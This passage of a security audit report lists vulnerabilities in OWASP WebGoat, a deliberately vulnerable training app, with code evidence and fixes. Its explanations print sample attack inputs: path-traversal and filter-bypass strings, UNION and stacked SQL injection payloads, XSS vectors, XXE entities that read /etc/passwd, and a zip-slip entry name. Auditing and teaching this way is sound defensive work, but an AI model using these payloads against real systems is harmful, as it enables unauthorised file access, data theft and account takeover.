- **Explanation**: The `fullName` parameter is fully attacker-controlled and is used directly as the target filename without any canonicalization or validation. A request with `fullName=../../../../../etc/passwd` (or `..\..\windows\...` on Windows) causes the uploaded file contents to be written outside the intended per-user upload directory, overwriting arbitrary files writable by the application process. The `attemptWasMade`/`solvedIt` checks only affect the lesson result, not the write, which happens before any check.

### [MEDIUM] Path Traversal in user directory creation
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
```
- **Explanation**: `username` is concatenated into the directory path without sanitization. A crafted username such as `../../otherUser` makes the code recursively delete an arbitrary directory under the WebGoat home directory (`FileSystemUtils.deleteRecursively`) and then create a new directory at an attacker-chosen location, enabling destructive file-system manipulation (deletion of other users' data or application files).

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete path traversal sanitization (blacklist bypass)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only mitigation is a naive blacklist removal of the literal string `../`. This is bypassable in multiple ways: `....//` (which collapses to `../` after one replacement pass), `..%2f` if the value is URL-decoded downstream, or on Windows systems `..\` (backslash separator) which is not filtered at all. An attacker can supply a `fullNameFix` such as `....//....//....//etc/passwd` or `..\..\..\secret.txt` to write or read files outside the intended directory, resulting in arbitrary file write/read on the server. A robust fix requires canonicalizing the path and verifying it resolves within the intended base directory (e.g., `Path.normalize()` + `startsWith(baseDir)` check), not string replacement.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal in profile picture retrieval via URL-encoded input
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-101`
- **CWE**: CWE-23
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
...
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The blacklist check operates on the raw query string, but `request.getParameter("id")` returns the URL-decoded value. An attacker sends `?id=%2e%2e%2fpath-traversal-secret` (or `%2e%2e%5c` on Windows); the encoded string contains neither `..` nor `/`, so the filter passes, while the decoded `id` becomes `../path-traversal-secret`, resolving to the parent directory's secret file. The file's contents are then returned in the HTTP response (the `path-traversal-secret.jpg` branch returns the raw bytes), leaking arbitrary files reachable via relative traversal from the cat pictures directory (e.g. `%2e%2e%2f%2e%2e%2f...` to reach other locations). Impact: arbitrary file read on the server. The check should be applied to the decoded, canonicalized path and validated against the intended directory.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip — arbitrary file write via unvalidated ZIP entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The ZIP entry name is used directly to construct the destination path without validating it against path traversal. An attacker uploads a ZIP containing an entry named e.g. `../../../../etc/cron.d/evil` (or `..\\..\\webapps\\shell.jsp` on Windows). `new File(tmpDir, "../...")` resolves outside the temp directory, and `Files.copy` with `REPLACE_EXISTING` writes attacker-controlled content to an arbitrary location writable by the server process, potentially achieving remote code execution (e.g., overwriting config files, cron jobs, or webapp files). The fix is to canonicalize the destination and verify it remains within the extraction directory (or reject entries containing `..` / absolute paths).

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [MEDIUM] Authentication cookie lacks integrity protection and HttpOnly flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:73-77`
- **CWE**: CWE-565 (Reliance on Cookies without Validation and Integrity Checking)
- **Evidence**:
```
String newCookieValue = EncDec.encode(lowerCasedUsername);
Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
newCookie.setPath("/WebGoat");
newCookie.setSecure(true);
response.addCookie(newCookie);
```
- **Explanation**: The session cookie value is derived solely from the username via `EncDec.encode` with no server-side signature/MAC binding it to the session. Anyone who can forge or tamper with the cookie value (e.g., by learning the encoding scheme) can impersonate any user, including `tom`, without credentials. Additionally, `setHttpOnly(true)` is never called, so the cookie is readable by JavaScript via `document.cookie`, enabling theft through XSS.

### [LOW] Exception message from attacker-controlled cookie reflected in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:90-93`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
try {
  cookieUsername = EncDec.decode(cookieValue).toLowerCase();
} catch (Exception e) {
  // for providing some instructive guidance, we won't return 4xx error here
  return failed(this).output(e.getMessage()).build();
}
```
- **Explanation**: The raw exception message produced while decoding an attacker-supplied cookie value is echoed back in the response. Internal implementation details of the encoder/decoder (class names, crypto/encoding internals) can leak, aiding an attacker in crafting a forged cookie.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Weak reversible cookie encoding allows cookie forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-40`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm) / CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
```
- **Explanation**: The cookie value is protected only by a chain of reversible transformations (lowercase, string reversal, hex, Base64) plus a static "salt" that is not a secret key. The salt is generated once per deployment (`RandomStringUtils.randomAlphabetic(10)`) and is embedded in every token, so an attacker who obtains a single valid cookie can recover it: Base64-decode, hex-decode, reverse, and strip the trailing 10 characters. They can then forge arbitrary cookie values (e.g., impersonate another user or flip an authorization flag) by re-applying the same transformations. No MAC or signature exists, so there is no integrity protection — any value the attacker constructs will be accepted by `decode()`. Impact: authentication/authorization bypass via cookie tampering.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL query and executed via `Statement.executeQuery()`. An attacker can supply a payload such as `Smith' union select userid,user_name,password,cookie,cookie,cookie,userid from user_system_data --` to extract arbitrary data from the database (e.g., other users' credentials), or terminate the query and inject additional statements depending on the backend. Impact: full disclosure of database contents accessible to the application user. Remediation: use a `PreparedStatement` with a bound parameter. (Note: this is an intentionally vulnerable WebGoat lesson endpoint; the flaw is by design but is real in the code as shown.)

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation in query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-controlled `action_string` request parameter is concatenated directly into the SQL statement and executed via `Statement.executeQuery`. An attacker can inject arbitrary SQL (e.g., `%' UNION SELECT ... --` or `'; DROP TABLE access_log --`), enabling data exfiltration from other tables or destructive statements (H2 allows multi-statement execution depending on configuration). Even though this is an intentionally vulnerable lesson endpoint, it is a real, exploitable injection reachable via `POST /SqlInjection/attack10`.

### [LOW] Reflected exception message in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:78-82`
- **CWE**: CWE-209
- **Evidence**:
```
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: Raw `SQLException.getMessage()` (and `Exception.getMessage()` at line 91) is embedded into the HTTP response without encoding. Database error messages can reflect attacker-supplied input (e.g., injected SQL fragments or quotes), enabling reflected XSS in the rendered output and leaking internal database/schema details to the attacker.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via string concatenation into PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: Although a `PreparedStatement` is used, the `userid` request parameter (`accountName`) is concatenated directly into the query string instead of being bound as a parameter. An attacker can supply e.g. `userid=1 OR 1=1` (or `userid=x' UNION SELECT ... --`) to bypass the `Login_Count` filter, dump arbitrary rows from `user_data`, or execute UNION-based/stacked injection depending on the DB. The results (including rows from other users) are returned in the HTTP response, enabling full data exfiltration from the lesson database. The fix is to bind `accountName` as a second parameter (`userid= ? and ...` with `query.setString(2, accountName)`).

### [MEDIUM] Reflected XSS via unencoded user input in responses
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:57-61`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "Could not parse: "
        + login_count
        + " to a number"
        + "<br> Your query was: "
        + queryString.replace("?", login_count))
```
- **Explanation**: The raw `login_count` (and, via `queryString`, `accountName`) request parameters are reflected verbatim into the response output without HTML encoding. Since the endpoint is a `@RestController` returning attacker-controlled strings that the client renders as HTML, an attacker can craft a link such as `?login_count=<img src=x onerror=alert(document.cookie)>&userid=1` that executes attacker JavaScript in the victim's browser session when visited, enabling session hijacking or actions on behalf of the victim. All reflected user input should be HTML-escaped before inclusion in output.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL query. An attacker can submit `name = ' OR '1'='1` (or a UNION SELECT) to bypass authentication and dump arbitrary table data from the database. Even though this is an intentionally vulnerable lesson endpoint, it is a live, exploitable SQL injection reachable via `POST /SqlInjection/attack8`. Parameterized `PreparedStatement` should be used in production code.

### [MEDIUM] Second-order SQL injection in logging function
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137-142`
- **CWE**: CWE-89
- **Evidence**:
```java
String logQuery =
    "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";

try {
    Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
    statement.executeUpdate(logQuery);
```
- **Explanation**: The `log()` method builds the INSERT statement by concatenation. Although single quotes are replaced with double quotes, an attacker can inject double quotes into `name`/`auth_tan` (e.g. `name = ' OR 1=1 --` becomes `" OR 1=1 --`), breaking out of the log query's string literal and executing arbitrary SQL (e.g. stacked statements or data exfiltration via the INSERT). The log query should also use a `PreparedStatement`.

### [MEDIUM] Reflected XSS via unescaped database values in generated HTML
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:110,118`
- **CWE**: CWE-79
- **Evidence**:
```java
table.append("<th>" + resultsMetaData.getColumnName(i) + "</th>");
...
table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Query results (which can contain attacker-controlled data injected via the SQLi above, or stored data) are embedded into HTML without encoding and returned in the response output. An attacker can store or inject `<script>alert(1)</script>` into a column value and execute JavaScript in the victim's browser session when the result table is rendered.

### [LOW] Verbatim exception messages returned to the user
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:88-90`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (SQLException e) {
  return failed(this)
      .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
      .build();
```
- **Explanation**: Raw `SQLException` messages are reflected back to the client, leaking database schema, table names, and query structure that assist attackers in crafting injection payloads.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL statement executed at line 65. An attacker can break out of the string literal (e.g., `name = Smith'--` or supplying `'; UPDATE employees SET salary = 999999 WHERE auth_tan = '3SL99A'--` for `auth_tan`) to alter query logic or execute stacked statements, modifying or reading arbitrary data in the database. Impact: full manipulation of the application's database contents and unauthorized data access. Fix: use a `PreparedStatement` with bound parameters. (Note: this is an intentionally vulnerable WebGoat lesson endpoint; the same flaw pattern must not ship in production code.)

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [HIGH] Insecure Deserialization via XStream (CVE-2013-7285 pattern)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: User-controlled `payload` is deserialized by XStream with no security framework configured (no `XStream.addPermission`/`denyTypes`), allowing arbitrary object instantiation. An attacker can supply a crafted XML (e.g., dynamic proxy / `EventHandler`-based gadget as in CVE-2013-7285) to achieve remote code execution on the server. The string replacements (lines 34–40) are trivially bypassed and provide no security. This is intentional for the lesson, but in the code as shown it is a real exploitable deserialization flaw.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unencoded user input echoed in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
.output(cart.toString())
```
- **Explanation**: The attacker-controlled request parameter `field1` is concatenated directly into an HTML string that is returned in the response `output` and rendered by the client without any HTML encoding or output escaping. The only check is the `XSS_PATTERN` regex (lines 52, 74), which is a blocklist-style filter matching only `<script>alert(...)</script>` / `<script>console.log(...)</script>` and is trivially bypassed (e.g., `<img src=x onerror=alert(1)>`, `<svg onload=alert(1)>`, or `<script>alert(1)</script >` variants). An attacker can craft a link to `/CrossSiteScripting/attack5a?...&field1=<img src=x onerror=...>` that executes arbitrary JavaScript in the victim's session context (session/cookie theft, actions on behalf of the user). Note: this is an intentionally vulnerable WebGoat lesson endpoint, but the weakness is real in the code as shown.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection in user-supplied XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The raw request body (`commentStr`), fully attacker-controlled, is passed to `comments.parseXml()` for XML parsing. The `false` flag (in contrast to the secure parsing used elsewhere in the lesson package, which disables DTDs/external entities) indicates external entities are permitted. An attacker can submit a comment containing a DTD with an external entity (e.g., `<!ENTITY xxe SYSTEM "file:///home/webgoat/XXE/<user>/secret.txt">` or an OOB payload pointing at WebWolf/an attacker-controlled server) to read arbitrary local files or perform SSRF. This is the intended vulnerability of the blind XXE lesson: the parsed file contents are reflected via `comment.getText()` (line 80–83) or exfiltrated out-of-band, exposing the per-user secret file and any other readable file on the server.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection in XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```java
var xif = XMLInputFactory.newInstance();

// TODO fix me disabled for now.
if (securityEnabled) {
  xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
  xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
}

var xsr = xif.createXMLStreamReader(new StringReader(xml));

var unmarshaller = jc.createUnmarshaller();
return (Comment) unmarshaller.unmarshal(xsr);
```
- **Explanation**: The `XMLInputFactory` is created with default settings. External DTDs and schemas are only blocked when `securityEnabled` is true; when the caller passes `false` (the vulnerable configuration of this lesson), the parser accepts a user-supplied XML document containing a DOCTYPE with external entities. An attacker posting a comment can supply a payload such as `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><author>&xxe;</author><text>x</text></comment>` to read local files, or use `http://`/`ftp://` entities for SSRF. Since the unmarshalled `Comment` content is rendered back to the user, exfiltrated file contents are returned in the response. Additionally, even with `securityEnabled=true`, DTD processing itself is not disabled (`SUPPORT_DTD`/`IS_SUPPORTING_EXTERNAL_ENTITIES` remain at defaults), so internal entity expansion (billion laughs, CWE-776) is still possible. The fix is to unconditionally set `ACCESS_EXTERNAL_DTD`/`ACCESS_EXTERNAL_SCHEMA` to `""` and disable DTD support.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection in XML comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
  try {
    Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts attacker-controlled raw XML in the request body and passes it to `comments.parseXml(commentStr, false)`. The `false` flag (per WebGoat's `CommentsCache.parseXml`) disables the secure-processing/external-entity protections, allowing the parser to resolve external entities. An attacker sends a `Content-Type: application/xml` POST with a payload such as `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///">]><comment><text>&xxe;</text></comment>` to read arbitrary local files (the lesson's own success check for `/usr`, `/etc`, etc. confirms file-read via entity expansion is the intended exploit path), perform SSRF via `http://` entities, or cause DoS via billion-laughs entity expansion.

### [LOW] Verbose exception stack trace returned in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  String error = ExceptionUtils.getStackTrace(e);
  attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
}
```
- **Explanation**: The full stack trace of any exception thrown while parsing attacker-supplied XML is returned verbatim in the HTTP response. This leaks internal implementation details (file paths, library versions, parser behavior) that help an attacker refine XXE/file-read payloads and fingerprint the environment.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an arbitrary, attacker-controlled XML body (`@RequestBody String commentStr`) and parses it with external entities enabled (the `false` flag disables the secure-processing protection in `CommentsCache.parseXml`). An attacker can submit a crafted XML document with a malicious DTD to read arbitrary local files (e.g., `file:///etc/passwd`), perform SSRF against internal services, or exfiltrate data via out-of-band channels — exactly what the served sample DTD at `/xxe/sampledtd` (lines 82–89) demonstrates by sending file contents to an external URL. Impact: local file disclosure, SSRF, and potential remote code execution depending on parser features.

### [LOW] Verbatim exception stack trace returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60-62`
- **CWE**: CWE-209
- **Evidence**:
```
error = ExceptionUtils.getStackTrace(e);
...
return failed(this).output(error).build();
```
- **Explanation**: Full internal exception stack traces (including parser internals, file paths, and library versions) are returned in the HTTP response to any user who submits malformed input, aiding attackers in fingerprinting the server and refining XXE/injection payloads.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload via attacker-controlled filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is fully attacker-controlled (the filename in the multipart part header) and is never sanitized or normalized. A client can send a filename like `../../../../etc/passwd` or `../../mails/john` so `Path.resolve()` escapes the per-user directory `fileLocation/<username>`, allowing arbitrary file write (and delete via `Files.deleteIfExists`) anywhere the process has permissions — e.g. overwriting configuration files, cron scripts, or other users' uploaded files, leading to remote code execution. Fix by normalizing and verifying the resolved path starts with the destination directory, and using only the basename of the original filename.

### [MEDIUM] Reflected input passed to view without validation (`uploadSuccess` request parameter)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:112-114`
- **CWE**: CWE-79
- **Evidence**:
```java
var uploadMessage = request.getParameter("uploadSuccess");
if (StringUtils.hasText(uploadMessage)) {
  modelAndView.addObject("uploadSuccess", uploadMessage);
```
- **Explanation**: The raw `uploadSuccess` query parameter is reflected into the `files` view. If the template renders it unescaped (e.g. `th:utext` or a non-escaping engine), an attacker can craft a link like `/files?uploadSuccess=<script>...</script>` and trick an authenticated victim into visiting it, executing attacker JavaScript in the victim's session (session hijacking, actions on their behalf). Only the fixed constants `UPLOAD_SUCCESSFUL`/`NOTHING_TO_UPLOAD`/`UPLOAD_TOO_LARGE` should be accepted; the parameter should not be echoed verbatim.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [HIGH] Uploaded files served publicly without authentication
- **File**: `src/main/java/org/owasp/webwolf/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The `/files/**` resource handler maps directly to the file-server directory where WebWolf stores user-uploaded files. Static resource handlers bypass Spring Security's per-user authorization (files are served to any unauthenticated requester). Any user (or anonymous attacker) who knows or guesses the file name can retrieve files uploaded by other users, e.g. mail attachments or files staged for the "missing function level access control" lessons, leading to unauthorized disclosure of other users' data.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Use of NoOpPasswordEncoder (plaintext password storage)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-261 / CWE-916
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: Passwords are stored and compared in plaintext. Any database leak exposes all user credentials directly, and the same password may be reused elsewhere. Should use BCrypt/Argon2.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled, an attacker can forge authenticated requests (e.g., POST `/files`, `/requests`, password changes) from any site a logged-in user visits, since session cookies are sent automatically.

### [MEDIUM] Unauthenticated file upload endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-306
- **Evidence**:
```
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: Anyone can POST files to `/files` without authentication, allowing arbitrary unauthenticated users to store content on the server (e.g., for phishing payloads or storage abuse), combined with the unauthenticated GET on `/files/**` making uploaded content publicly retrievable.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

### [MEDIUM] Plaintext password storage on user registration
- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:31`
- **CWE**: CWE-256
- **Evidence**:
```
public void addUser(final String username, final String password) {
  userRepository.save(new WebWolfUser(username, password));
}
```
- **Explanation**: The password is passed directly to the `WebWolfUser` constructor and persisted without any hashing (no `PasswordEncoder`/`BCrypt` is applied anywhere in this service). If `WebWolfUser` stores the raw value, an attacker with database access (via SQL injection, backup leak, etc.) obtains all user credentials in cleartext, enabling account takeover and credential reuse attacks. The password should be encoded with a strong adaptive hash (e.g., BCrypt) before persistence.

## src/main/resources/application-webgoat.properties

### [HIGH] Sensitive Actuator endpoints exposed (`env`, `configprops`)
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: Exposing the `env` and `configprops` endpoints over the web allows any unauthenticated attacker who can reach the application to retrieve the full Spring environment and configuration, including secrets such as `WEBGOAT_KEYSTORE_PASSWORD`, OAuth client secrets (`WEBGOAT_OAUTH_CLIENTSECRET`), and database credentials. Combined with `show-details=always` on health, this leaks internal infrastructure details. If Spring Boot Actuator is on a version without the post-2.x `env` masking or the properties are shown, this is direct secret disclosure.

### [MEDIUM] Stack traces always included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Forcing stack traces in all error responses discloses internal class names, file paths, framework versions, and potentially sensitive data (e.g., SQL fragments, parameter values) to any attacker who can trigger an exception, aiding further exploitation.

### [LOW] Hardcoded default keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore password defaults to the trivially guessable value `password` and the keystore is bundled in the classpath (`classpath:goatkeystore.pkcs12`). Anyone with the JAR can extract the keystore and its private key. When TLS is enabled (`WEBGOAT_SSLENABLED=true`), the deployed key is compromised.

### [LOW] TLS disabled by default
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319 (Cleartext Transmission of Sensitive Information)
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: HTTPS is off unless explicitly enabled, so sessions, credentials, and lesson data are transmitted in cleartext by default and are vulnerable to interception.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [LOW] Hardcoded credentials in client-side code
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password for user `Jerry` is hardcoded in JavaScript shipped to the browser. Anyone can view the page source and obtain valid login credentials, allowing authentication as that user. Credentials must never be embedded in client-side code; the login should be performed by the user supplying their own password.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM XSS via injection of server-controlled feedback/output into HTML
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-182`
- **CWE**: CWE-79
- **Evidence**:
```
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    ...
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
```
- **Explanation**: The `feedback` and `output` values returned by the assignment endpoints (which in WebGoat echo user-supplied input, e.g. reflected output of submitted attack parameters) are inserted directly into the DOM with jQuery `.html()`, so any HTML/script content is executed in the user's session. The `removeSlashesFromJSON` helper actively strips backslash escape sequences (`\\(` → `$1`), defeating any server-side escaping that relies on backslash-encoding (e.g. escaped quotes/HTML entities), making it easier to break out of encoded output. An attacker who can get a victim to submit a crafted value to an assignment (or inject it into lesson content) achieves stored/reflected XSS in the victim's authenticated WebGoat session, enabling session hijacking or privileged actions. The sink should be `.text()` or the output must be HTML-escaped after unescaping.

### [LOW] Reflected content rendered into page from 403 error response
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:154-158`
- **CWE**: CWE-79
- **Evidence**:
```
if (data.status == 403) {
    this.renderFeedback(data.responseText);
}
```
- **Explanation**: The raw `responseText` of an error response is passed to `renderFeedback`, which injects it via `.html()`. If any proxied endpoint or error page reflects attacker-controlled input (e.g., a URL path or parameter echoed in a 403 body), that content is executed as HTML in the user's session. Impact is limited compared to the feedback/output sink above, but the same `.html()` sink is reached with untrusted error-page content.
